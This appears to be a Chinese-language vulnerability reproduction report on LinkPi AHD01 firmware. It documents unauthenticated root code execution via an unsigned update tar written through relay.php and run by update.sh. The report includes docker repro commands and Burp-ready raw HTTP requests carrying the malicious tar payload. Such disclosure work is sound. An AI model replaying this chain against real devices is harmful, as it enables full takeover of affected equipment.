# VULN-update-unsigned-tar-runonce-rce —— LinkPi AHD01 20260930 未验签升级包 `update.sh` 解包执行（relay 写 `/link/update/payload.tar` → `tar -xof` + `runOnce.sh`，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi AHD01（HiSilicon HI3516CV610，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:ad5746d37068b844946ea8282b72dee01534b1239ae94a2161583ac9e86d264d`）
- 组件：`/link/shell/update.sh` + `relay.php conf/saveConfigFile`（写 `/link/update/`）
- 根因：
  - `update.sh` 对 `/link/update/` 里的升级包不做签名/哈希校验，直接 `tar -xof ... -C /` 并执行包内 `link/shell/runOnce.sh`。
  - 未认证 `relay.php conf/saveConfigFile` 能把任意 tar 写到 `/link/update/payload.tar`（该目录 0777），无需上传接口。
- 触发：未认证 `POST /link/relay.php conf/saveConfigFile` 写 `/link/update/payload.tar`（USTAR 包，含 `link/shell/runOnce.sh` 0777，命令写 `id > /link/config/upd_<x>.txt` 并带 nonce）→ `update.sh` 被触发（真机：重启后 init.sh 第 5 行）。
- 可观察现象（实测）：
  - `relay.php` 写 tar 返回 `{"result":"OK"}`。
  - watcher 执行 update.sh 后 `GET /config/upd_782af54c.txt` 返回 `uid=0(root)` 与 `nonce=RV-...`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-update-unsigned-tar-runonce-rce.pcap`（152 帧，sha256 `22c7030a1900285796b9fd2b8f630d82137100bc4768ffbfdb51fca2ee894179`）、`poc/VULN-update-unsigned-tar-runonce-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 真机时序：`init.sh` 第 5 行每次启动执行 `/link/shell/update.sh`（root）。因此真机路径：未认证写 `/link/update/<file>` → 设备重启 → 开机 update.sh `mv` 成 `update.tar` → `tar -xof ... -C /` → `runOnce.sh` 执行。未认证重启入口 `relay.php system/systemReboot` 可达（200 success），但容器无 CAP_SYS_BOOT，未实测重启。
- 前提：`/link/update` 为空（出厂状态；有残留文件时 `mv` 可能报错但不影响 `need_upt=true`，下游 `tar -xof /link/update/update.tar` 仍执行）。
- 本实验容器内：镜像只起 php-fpm/nginx，不走 vendor init.sh。用容器内 watcher（docker exec）等待 `/link/update` 非空后按 init.sh 第 5 行执行 `. /etc/profile; sh /link/shell/update.sh`。镜像未改。
- update.sh 的其它副作用（容器内已观察）：`cp -rd /link/config /tmp/history_config`、`tar -xof … -C /`、`rm /link/update/*`、可选 `healConf.php`；执行后 `/link/shell/runOnce.sh` 被 update.sh 自己 `rm`。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-ahd01-20260930.zip`（61,583,255 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3516CV610/rootfs/rootfs-ahd01-20260930.zip`，
  Last-Modified 2026-10-10）
  - zip sha256：`602eea01f447809aaac3754586a649d55fa76ab49c89692c6bbbe403190a3dba`
  - `rootfs.ubifs`（UBI 镜像，73,793,536 字节，卷号 164009923）sha256：`5339b12183e64d10ad4cc71167dba1cc052ebdcded13b463507503731c53e559`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.ubifs`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=286, files=1717, exec=794, links=1557；
    ubireader 在非 root 下提取为 0644）；`var/run/crond.reboot` 原 inode 000，chmod 644 供 docker build 读取。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI 20260930 逐字节一致（与 ENC1 比对仅 ENC1 多 `mixer/`）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/link/shell` 与 MINI 20260930 一致，仅 `app.sh` 的默认（非 developer）分支少 `/link/bin/onvif/wsdd` 与 `/link/bin/onvif/onvif_srvd` 两行（`start_monitor()` 因之不启动 onvif）；
    与 ENC1V3 相比另差 `init/chip.sh`（HI3516CV610 初始化）与 `uvc.sh`。`/usr/nginx/conf` 与 ENC1V3 逐字节一致。
- **镜像**：`linkpi-ahd01:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:ad5746d37068b844946ea8282b72dee01534b1239ae94a2161583ac9e86d264d`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（musl，`/lib/ld-musl-arm.so.1`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（静态链接，不需要 LD_LIBRARY_PATH）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（stat XML 内 `<nginx_http_flv_version>1.2.4</...>`），
    `X-Powered-By: PHP/7.3.29`（比 ENC1V3 的 PHP 8.0.28 更旧），php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 / ENC1V3 的差异**（迁移对照用）：
  1. 芯片 HI3516CV610（ENC1 为 HI3520DV400，ENC1V3 为 SS524V100）；rootfs 为 UBIFS；
     AHD01 是 AHD 输入机型（`hardware.json` `interfaceV[0].name=AHD`、`board.json` 解码 `ARK7128`），
     MINI 是 HDMI 输入（`IT6801`）；rootfs 与 MINI 20260930 除 11 个配置文件（board/hardware/config/group/fac
     与 `app.sh`）外逐字节一致。
  2. `/link/webflex`（全部 PHP）与 ENC1 / ENC1V3 / MINI 字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.34.1**（ENC1 1.20.2；ENC1V3 1.31.1）——`tar` 拒绝符号链接成员；
  4. **PHP 7.3.29**（ENC1 / ENC1V3 为 8.0.28）且构建**缺 `uniqid()`**——`lph_login` 端点 fatal（500）；
  5. **没有 `/link/bin/Monitor`**（app.sh 的 `mk_mon_monitor` 在 HI3516CV610 上也返回空）→ `/RPC6`(7020) 无后端，
     Monitor 入口在本机不可达；
  6. `/etc/group` 里 gid 0 同时被命名为 `audio`（`audio:x:0:audio` 排在 root 之后），BusyBox `id` 显示
     `gid=0(audio) groups=0(audio)`（不是 gid 变了，是名字查找取到了 audio）；
  7. `service.json`：ndi/sls/frp/trans=false（ENC1V3 的 ndi/sls/frp 为 true）；无 PTZ/IT6630/Scriptor/mqtt/sls/gdb；
     新增 `uvc.sh`、`misc/capture.json`、`trans.json`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 挂一个等待 `/link/update` 非空后执行 `update.sh` 的 watcher（等价于重启后 init.sh 第 5 行）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_ahd01_20260930 linkpi-ahd01:20260930
PORT=$(docker port linkpi_ahd01_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_ahd01_20260930 sh -c '. /etc/profile; i=0; while [ $i -lt 900 ]; do [ -n "$(ls -A /link/update 2>/dev/null)" ] && break; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/update.sh > /tmp/update.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-update-unsigned-tar-runonce-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-update-unsigned-tar-runonce-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/upd_782af54c.txt` | 404 | 153 |
| 42 | `POST /link/relay.php` | 200 |  |
| 57 | `GET /config/upd_782af54c.txt` | 404 | 153 |
| 69 | `GET /config/upd_782af54c.txt` | 404 | 153 |
| 81 | `GET /config/upd_782af54c.txt` | 404 | 153 |
| 93 | `GET /config/upd_782af54c.txt` | 404 | 153 |
| 105 | `GET /config/upd_782af54c.txt` | 404 | 153 |
| 117 | `GET /config/upd_782af54c.txt` | 200 | 75 |
| 129 | `GET /config/upd_src_86b4646f.txt` | 200 | 3150 |
| 145 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a40bf04caeac931be5177b37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=164accae0a3bd02f69dbdbfc2f6a0cd6; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/upd_<hex>.txt` → 404

```http
GET /config/upd_782af54c.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a40bf04caeac931be5177b37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `update/payload.tar`（无签名校验）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 60276
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-a40bf04caeac931be5177b37
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "update/payload.tar", "data": "link/shell/runOnce.sh\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u00…（后续 60016 字节省略）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：body 共 60 276 字节：`data` 是把 USTAR tar（含 `link/shell/runOnce.sh`，mode 0777）按 JSON 字符串转义后的内容（`\u0000` 是 tar 的 NUL 填充）。完整构造见 `poc/VULN-update-unsigned-tar-runonce-rce.py` 的 `build_tar()`。

### 第 4 步：读回：`GET /config/upd_<hex>.txt` → `uid=0(root)` + `nonce=…`（init.sh 第 5 行 `update.sh` 解包 tar 并执行 `runOnce.sh`）

```http
GET /config/upd_782af54c.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a40bf04caeac931be5177b37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(audio) groups=0(audio)
nonce=RV-a40bf04caeac931be5177b37
```

注：容器内 `update.sh` 由启动流程/watcher 触发（PoC 用 docker exec 等价模拟），无额外 HTTP 请求。

### 第 5 步：来源：`GET /config/upd_src_<hex>.txt`

```http
GET /config/upd_src_86b4646f.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a40bf04caeac931be5177b37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 050011AC:0050 0141A8C0:6AFF 01 00000000:00000000 00:00000000 00000000     0        0 452816224 1 00000000cf9e787f 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-update-unsigned-tar-runonce-rce.pcap`：**152 帧**；sha256 `22c7030a1900285796b9fd2b8f630d82137100bc4768ffbfdb51fca2ee894179`
- nonce：`RV-a40bf04caeac931be5177b37`（MANIFEST 同名；PCAP 原始字节出现 **13** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57162`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/upd_782af54c.txt -> 404 before trigger: HTTP 404` |
| PASS | `tar: built USTAR with link/shell/runOnce.sh (mode 0777), 10240 bytes, ASCII/JSON-safe: 10240 bytes` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/update/payload.tar: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `verify: GET /config/upd_782af54c.txt -> uid=0(root) (update.sh tar extraction + runOnce.sh): HTTP 200 body='uid=0(root) gid=0(audio) groups=0(audio)\nnonce=RV-a40bf04caeac931be5177b37'` |
| PASS | `nonce: probe output carries the run nonce: nonce=RV-a40bf04caeac931be5177b37` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.5', 80, '192.168.65.1', 27391)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径（容器无法 reboot）。
- 末尾 `healConf.php` 分支。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-update-unsigned-tar-runonce-rce.md`
